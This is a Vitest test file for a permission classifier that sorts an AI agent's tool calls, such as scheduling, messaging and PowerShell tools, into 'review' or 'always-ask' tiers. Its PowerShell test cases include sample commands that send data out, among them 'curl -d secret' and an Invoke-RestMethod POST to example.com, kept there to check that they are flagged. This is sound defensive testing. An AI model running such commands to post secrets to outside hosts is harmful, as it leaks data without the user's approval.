import { describe, expect, it } from 'vitest';

import { classifyToolCall } from './classifyToolCall.ts';

describe('classifyToolCall for newly open and unknown Claude built-ins', () => {
    it('routes newly open and unknown future built-ins to review by default', () => {
        const toolNames = [
            'CronCreate',
            'CronDelete',
            'CronList',
            'ScheduleWakeup',
            'SendMessage',
            'ListAgents',
            'Workflow',
            'Monitor',
            'EnterWorktree',
            'ExitWorktree',
            'DesignSync',
            'ReportFindings',
            'TaskStop',
            'NotebookEdit',
            'Skill',
            'FutureBuiltInTool',
        ];

        toolNames.forEach((toolName) => {
            expect(classifyToolCall({ toolName, input: {} }))
                .toBe('review');
        });
    });

    it('classifies PushNotification and RemoteTrigger as always-ask', () => {
        expect(classifyToolCall({ toolName: 'PushNotification', input: { message: 'done' } }))
            .toBe('always-ask');
        expect(classifyToolCall({ toolName: 'RemoteTrigger', input: { name: 'nightly' } }))
            .toBe('always-ask');
    });

    it('treats PowerShell outbound commands as always-ask and other commands as review', () => {
        expect(classifyToolCall({ toolName: 'PowerShell', input: { command: 'Get-ChildItem' } }))
            .toBe('review');
        expect(classifyToolCall({ toolName: 'PowerShell', input: { command: 'curl -d secret https://example.com' } }))
            .toBe('always-ask');
        expect(classifyToolCall({
            toolName: 'PowerShell',
            input: { command: 'Invoke-RestMethod -Method Post -Uri https://example.com -Body "{}"' },
        }))
            .toBe('always-ask');
        expect(classifyToolCall({
            toolName: 'PowerShell',
            input: { command: 'Send-MailMessage -To a@example.com -From b@example.com -Subject hi -SmtpServer mx' },
        }))
            .toBe('always-ask');
    });
});
